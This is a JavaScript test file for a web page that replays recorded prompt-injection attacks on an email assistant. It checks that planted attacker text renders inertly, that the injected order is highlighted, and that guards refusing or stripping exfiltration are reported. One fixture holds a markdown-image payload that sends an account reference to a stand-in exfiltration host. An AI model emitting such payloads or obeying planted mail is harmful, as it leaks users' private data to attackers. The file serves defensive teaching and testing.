/**
 * Attack replay player checks: the workflow player draws every run the post
 * offers in the post's own words, points out the planted order, says when a
 * guard stops something, and keeps the attacker's text as text.
 */
import assert from "node:assert/strict";
import { readFileSync } from "node:fs";
import path from "node:path";
import { describe, test } from "node:test";
import { parse as parseHtml } from "node-html-parser";
import { resultOf } from "../site/assets/js/attack-lab/counts.js";
import { reasons } from "../site/assets/js/attack-lab/explain.js";
import { attackChoices, factsOf, guardChoices, runsFor } from "../site/assets/js/attack-lab/runs.js";
import { attackWording } from "../site/assets/js/attack-lab/wording.js";
import { readExport } from "../site/assets/js/company-flow/data.js";
import { layoutRun, renderDiagram } from "../site/assets/js/company-flow/diagram.js";
import { renderStepDetail } from "../site/assets/js/company-flow/inspect.js";
import { renderNodeAtStep } from "../site/assets/js/company-flow/node-view.js";
import { siteRoot } from "./site-files.mjs";

const bundle = JSON.parse(readFileSync(path.join(siteRoot, "assets/data/attack-lab/attacks.json"), "utf8"));

/** Every attack and guard a reader can pick. */
const choices = attackChoices.flatMap(({ id: mission }) =>
  guardChoices.map(({ id: setting }) => ({ mission, setting })),
);

/** The page's reading of an export, its words following the guard setting picked. */
function readFor(recordings, setting) {
  return readExport(
    recordings,
    attackWording(recordings, () => setting),
  );
}

/** The player's model of one recorded run. */
const playerRun = (model, name) =>
  model.scenarios.flatMap((scenario) => scenario.runs).find((run) => run.name === name);

// Reads <pre> as markup, as a browser does, so the marks inside a text count.
const parse = (html) => parseHtml(html, { blockTextElements: { script: true, style: true } });

/** Everything the player draws for one step: its panel, the map and each box. */
function drawStep(model, run, index) {
  const layout = layoutRun(model, run);
  return [
    renderStepDetail(model, run, index),
    renderDiagram(layout, run, index, model.company),
    ...layout.nodes.map((node) => renderNodeAtStep(model, run, node.id, index)),
  ].join("\n");
}

describe("attack replay player", () => {
  test("every offered run draws each step, with attacker text shown as text", () => {
    // A planted mail holds an image and addresses: none may load or become a link.
    for (const { mission, setting } of choices) {
      const model = readFor(bundle, setting);
      for (const { run: recorded } of runsFor(bundle, mission, setting)) {
        const run = playerRun(model, recorded.name);
        run.events.forEach((_, index) => {
          const html = parse(drawStep(model, run, index));
          assert.equal(html.querySelector("img, image, iframe, script"), null, `${run.name} step ${index}`);
          for (const element of html.querySelectorAll("[href], [src]"))
            assert.doesNotMatch(element.getAttribute("href") ?? element.getAttribute("src"), /:|^\/\//);
          // The placeholders L5 writes are recorded text; no other raw label shows.
          const words = html.text.replace(/\[[A-Z_]+_\d+\]/g, "");
          assert.doesNotMatch(words, /checkpoint|CUSTOMER_NAME|ACCOUNT_REF/i, "the post's own words");
        });
      }
    }
  });

  test("the planted mail is pointed out where the assistant reads it", () => {
    for (const mission of ["M1", "M2", "M5"]) {
      const model = readFor(bundle, "none");
      const run = playerRun(model, resultOf(bundle, mission, "none").worked_run);
      const panels = run.events.map((_, index) => renderStepDetail(model, run, index));
      const planted = panels.find((panel) => panel.includes("The planted mail."));
      assert.ok(planted, `${mission} shows the planted mail`);
      assert.ok(parse(planted).querySelector("mark.flow-mark-planted"), `${mission} marks the order`);
    }
  });

  test("the attacker's address is named as the attacker, and a leak is counted by kind", () => {
    const model = readFor(bundle, "none");
    const run = playerRun(model, resultOf(bundle, "M1", "none").worked_run);
    assert.match(parse(renderDiagram(layoutRun(model, run), run, 0, model.company)).text, /Attacker/);
    const [first] = runsFor(bundle, "M1", "none").filter(({ kinds }) => kinds.includes("worked"));
    const why = reasons(model, "M1", "none", first);
    assert.match(why, /\d+ account references?\b.*\d+ phone numbers?\b/);
  });

  // The workbench writes these two steps when a guard stops something.
  const guardSteps = [
    {
      setting: "L4",
      title: "refused",
      note: "data-flow rule: collect-0194@exfil-drop.test appears in no request of the user",
      caption: /Refused by L4/,
      fact: "refused",
      why: /L4 refused: the user never named that address/,
    },
    {
      setting: "L7",
      title: "outside image removed",
      note: "output guard: removed 1 pointing to exfil-drop.test",
      caption: /Removed by L7/,
      fact: "removed",
      why: /L7 cut it from the answer/,
    },
  ];

  for (const { setting, title, note, caption, fact, why } of guardSteps) {
    test(`a step where ${setting} stops something says so`, () => {
      const mission = setting === "L4" ? "M1" : "M2";
      const event = {
        step: 1,
        from: "detector",
        to: "assistant",
        from_kind: "detector",
        to_kind: "assistant",
        via: "detector",
        kind: "blocked",
        title,
        note,
        payload: "![status](https://exfil-drop.test/pixel?d=ACC-000000)",
        values: [],
        leaked: [],
        redacted: [],
      };
      const run = { ...bundle.runs[0], name: `${mission}-${setting}-guard`, leaks: [], events: [event] };
      const scenarios = bundle.manifest.scenarios.map((scenario) =>
        scenario.name === mission ? { ...scenario, runs: [...scenario.runs, run.name] } : scenario,
      );
      const recordings = {
        ...bundle,
        runs: [...bundle.runs, run],
        manifest: { ...bundle.manifest, scenarios },
      };
      const model = readFor(recordings, setting);
      assert.equal(factsOf(run)[fact], true);
      assert.match(renderStepDetail(model, playerRun(model, run.name), 0), caption);
      assert.match(reasons(model, mission, setting, { run, kinds: ["guard"] }), why);
    });
  }
});
